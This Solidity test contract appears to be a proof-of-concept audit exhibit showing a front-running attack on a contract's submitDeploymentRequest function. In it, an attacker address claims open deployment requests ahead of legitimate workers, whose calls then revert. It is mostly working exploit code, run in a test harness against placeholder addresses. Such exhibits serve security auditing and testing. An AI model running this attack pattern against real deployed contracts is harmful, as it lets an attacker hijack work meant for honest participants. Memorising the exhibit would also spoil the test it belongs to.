// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_9_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        address victim1 = address(0x1111);
        address victim2 = address(0x2222);
        address victim3 = address(0x3333);
        _attacker(attacker);
        _victim(victim1);
        _victim(victim2);
        _victim(victim3);
        _protocol(address(blueprint));

        bytes32 pid1 = keccak256("pid1");
        bytes32 pid2 = keccak256("pid2");
        bytes32 pid3 = keccak256("pid3");
        bytes32 req1 = _createOpenRequest(pid1, "proposal1");
        bytes32 req2 = _createOpenRequest(pid2, "proposal2");
        bytes32 req3 = _createOpenRequest(pid3, "proposal3");

        bytes4 sel = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));

        // Probe before: legitimate worker picks up req1
        vm.prank(victim1);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), abi.encodeWithSelector(sel, pid1, req1));
        assertTrue(okBefore, "legit worker should succeed before attack");

        // Attack: attacker front-runs and picks up req2
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Probe after: victim2 tries to pick up req2 -> reverts
        vm.prank(victim2);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), abi.encodeWithSelector(sel, pid2, req2));
        assertFalse(okAfter, "victim should revert after attacker front-ran");

        // Confirm ordering dependency: victim-first defeats the attack
        vm.prank(victim3);
        blueprint.submitDeploymentRequest(pid3, req3);
        vm.prank(attacker);
        vm.expectRevert("requestID already picked by another worker, try a different requestID");
        blueprint.submitDeploymentRequest(pid3, req3);
    }

    function _createOpenRequest(bytes32 pid, string memory proposal) private returns (bytes32) {
        return blueprint.createProjectIDAndDeploymentRequest(pid, proposal, "server");
    }
}
